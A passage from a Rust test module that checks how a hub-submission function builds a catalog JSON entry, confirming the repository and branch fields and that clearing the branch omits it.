        assert_eq!(snippet["repo"], "alice/upstream-fork");
        assert_eq!(snippet["branch"], "pockets");

        // Explicitly clearing branch (`Some("")`) omits `"branch"` from the snippet.
        let cleared = check_hub_submission(&ctx, &project.id, None, Some(String::new()), false)
            .await
            .expect("check cleared branch");
        assert_eq!(cleared.resolved_branch, None);
        let cleared_snippet: serde_json::Value =
            serde_json::from_str(cleared.catalog_entry_json.as_deref().unwrap()).unwrap();
        assert!(cleared_snippet.get("branch").is_none());
    }
}
